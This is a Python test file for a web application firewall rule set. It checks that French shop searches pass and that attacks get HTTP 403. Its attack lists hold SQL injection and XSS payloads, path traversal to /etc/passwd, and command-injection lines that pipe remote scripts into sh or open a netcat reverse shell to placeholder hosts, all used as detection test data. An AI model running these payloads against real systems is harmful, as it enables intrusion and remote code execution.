# SPDX-License-Identifier: GPL-3.0-or-later
"""Recette V0.4.32-0.4.33 : contournements trouvés au fuzzing, recherches françaises et chargement du panneau."""
import http.client
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from urllib.parse import quote

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / 'app'))
import sg8g

RAW = (ROOT / 'app' / '8g.rules').read_text(encoding='ascii')
APACHE = shutil.which('apache2')
MODULES = Path('/usr/lib/apache2/modules')
PORT = 18202
PATTERNS = dict(sg8g.SG_INJECTIONS)

FRENCH_SEARCHES = ["offre d'alternance", "contrat d'alternance", "l'alternative", "l'été chaussettes", "d'occasion podcast",
                   "fiche d'information description", "j'ai oublié mon mot de passe reset", "l'hexagone",
                   "l'upload de fichiers", "qu'est-ce que le casting", "aujourd'hui update", "l'offre nulle part",
                   "jeu d'échecs set", "\"bon plan\" select", "robe d'été", "taille 38 (M)", "promo; soldes"]
ATTACKS = ["1 UNION SELECT 1,2,3--", "1' OR '1'='1", "1 AND SLEEP(5)", "1' AND extractvalue(1,concat(0x7e,version()))--",
           "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "'-alert(1)-'", "\";prompt`1`//",
           "../../../../etc/passwd", "&& curl http://x.y | sh", "; wget http://x.y/sh", "$(id)", "<%= 7*7 %>", "{{7*7}}"]


def hit(ident, text):
    return re.search(PATTERNS[ident], text, re.I) is not None


class Regles(unittest.TestCase):
    def test_rce_commande_et_argument(self):
        for text in ('&& curl http://x.y | sh', ';+wget+http://x.y/sh', '; wget http://x.y', '|nc -e /bin/sh 1.2.3.4 4444',
                     ';cat /etc/hosts', '; python3 -c import', '&& bash -i', ';id', '; whoami;', '| ls'):
            self.assertTrue(hit('SG-RCE', text), text)
        for text in ('jeu ; set', 'promo; soldes', 'curl', 'catalogue ; catégorie', 'pierre; papier; ciseaux', 'idée; id2',
                     'q=lisseur&tri=prix', 'comment;s', 'a=1;b=2'):
            self.assertFalse(hit('SG-RCE', text), text)

    def test_xss_sortie_de_chaine(self):
        for text in ("'-alert(1)-'", '";prompt`1`//', "'+confirm(document.domain)+'", '`;eval(atob(x))', "';fetch('//x')",
                     '%3Cscript%3Ealert(1)', '%3csvg/onload=x', '%3C/script%3E'):
            self.assertTrue(hit('SG-XSS', text), text)
        for text in ("l'alerte rouge", "c'est + eval", "rock'n'roll", "\"bon plan\" - promo", "l'-alerte", "prix: '12,50' + 3",
                     '%3Cb%3Epromo', '100%3c200', 'taille%3cimgx'):
            self.assertFalse(hit('SG-XSS', text), text)

    def test_ssti_balises_serveur(self):
        for text in ('<%= 7*7 %>', '<%=system("id")%>', '<%# x %>', '<% out.println(1) %>'):
            self.assertTrue(hit('SG-SSTI', text), text)
        for text in ('-20% <b>promo</b>', '<% de remise', '50%>', 'réduction de 10 % > 5 %'):
            self.assertFalse(hit('SG-SSTI', text), text)

    def test_qs040_reste_active(self):
        # V0.4.33 : choix de l'exploitant, 8G-QS-040 reste active par défaut (désactivable par domaine).
        self.assertNotIn('8G-QS-040', sg8g.DEFAULT_SKIP_RULES)
        index = (ROOT / 'panel' / 'index.php').read_text()
        view = (ROOT / 'panel' / 'view.php').read_text()
        self.assertIn("'8G-QS-019', '8G-QS-039'];", index)
        self.assertNotIn('8G-QS-040', view)

    def test_reenregistrement_demande(self):
        self.assertEqual((0, 4, 48), sg8g.RULES_VERSION)


class Panneau(unittest.TestCase):
    def test_un_seul_appel_au_chargement(self):
        index = (ROOT / 'panel' / 'index.php').read_text()
        self.assertEqual(1, index.count("sg8gJson(['panel'])"))
        for removed in ("sg8gJson(['catalogue'])", "sg8gJson(['status'])"):
            self.assertNotIn(removed, index)

    def test_panel_data_partiel(self):
        saved = (sg8g.domain_list, sg8g.RULES)
        guard, sg8g.root_required = sg8g.root_required, lambda: None
        self.addCleanup(setattr, sg8g, 'root_required', guard)
        sg8g.RULES = ROOT / 'app' / '8g.rules'
        try:
            sg8g.domain_list = lambda only_user=None: [{'user': 'admin', 'domain': 'a.test'}]
            data = sg8g.panel_data()
            self.assertEqual([{'user': 'admin', 'domain': 'a.test'}], data['domains'])
            self.assertGreater(len(data['catalogue']), 150)
            self.assertTrue(data['status']['ready'])

            def broken(only_user=None):
                raise RuntimeError('HestiaCP absent')
            sg8g.domain_list = broken
            data = sg8g.panel_data()
            self.assertIsNone(data['domains'])
            self.assertEqual('HestiaCP absent', data['domains_error'])
            self.assertGreater(len(data['catalogue']), 150)  # le reste est servi
        finally:
            sg8g.domain_list, sg8g.RULES = saved


def free(port):
    with socket.socket() as s:
        return s.connect_ex(('127.0.0.1', port)) != 0


@unittest.skipUnless(APACHE and (MODULES / 'mod_rewrite.so').is_file(), 'Apache absent')
class ApacheReel(unittest.TestCase):
    def test_recherches_servies_attaques_bloquees(self):
        # Réglages par défaut (8G-QS-040 active) : attaques bloquées, recherches françaises refusées par
        # 8G-QS-040 seule ; sans elle sur le domaine, toutes servies et attaques toujours bloquées.
        self.run_bench(list(sg8g.DEFAULT_SKIP_RULES), qs040=True)
        self.run_bench(list(sg8g.DEFAULT_SKIP_RULES) + ['8G-QS-040'], qs040=False)

    def run_bench(self, skipped, qs040):
        if not free(PORT):
            self.skipTest('port occupé')
        tmp = Path(tempfile.mkdtemp(prefix='sg8g-v068-'))
        (tmp / 'htdocs').mkdir()
        (tmp / 'htdocs' / 'index.html').write_text('ok')
        original = sg8g.LOG
        sg8g.LOG = tmp / 'absent' / 'blocked.log'
        try:
            rules = sg8g.render(RAW, list(sg8g.DEFAULT_OPTIONS), skipped_rules=skipped)
        finally:
            sg8g.LOG = original
        conf = tmp / 'httpd.conf'
        conf.write_text(f'''ServerRoot "/etc/apache2"
ServerName localhost
Listen 127.0.0.1:{PORT}
PidFile {tmp}/httpd.pid
ErrorLog {tmp}/error.log
LoadModule mpm_event_module {MODULES}/mod_mpm_event.so
LoadModule authz_core_module {MODULES}/mod_authz_core.so
LoadModule rewrite_module {MODULES}/mod_rewrite.so
LoadModule headers_module {MODULES}/mod_headers.so
<VirtualHost 127.0.0.1:{PORT}>
ServerName site.test
DocumentRoot "{tmp}/htdocs"
<Directory "{tmp}/htdocs">
Require all granted
</Directory>
{rules}
</VirtualHost>
''')
        proc = subprocess.Popen([APACHE, '-X', '-f', str(conf)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            for _ in range(50):
                if not free(PORT):
                    break
                time.sleep(0.1)

            def status(value, plus=False):
                encoded = quote(value, safe='-._~')
                if plus:
                    encoded = encoded.replace('%20', '+')
                c = http.client.HTTPConnection('127.0.0.1', PORT, timeout=5)
                c.request('GET', '/index.html?s=' + encoded, headers={'Host': 'site.test', 'User-Agent': 'Mozilla/5.0 Chrome/131'})
                r = c.getresponse(); r.read(); c.close()
                return r.status
            refused = [text for text in FRENCH_SEARCHES if status(text) == 403]
            for text in FRENCH_SEARCHES:
                self.assertEqual(status(text), status(text, True), text)  # %20 ou + : même verdict
            if qs040:
                self.assertIn("offre d'alternance", refused)
                self.assertNotIn("robe d'été", refused)
                self.assertNotIn('taille 38 (M)', refused)
            else:
                self.assertEqual([], refused)
            for text in ATTACKS:
                for plus in (False, True):
                    self.assertEqual(403, status(text, plus), (text, plus))
        finally:
            proc.terminate(); proc.wait(timeout=5)
            shutil.rmtree(tmp, ignore_errors=True)
            for _ in range(50):
                if free(PORT):
                    break
                time.sleep(0.1)


if __name__ == '__main__':
    unittest.main()
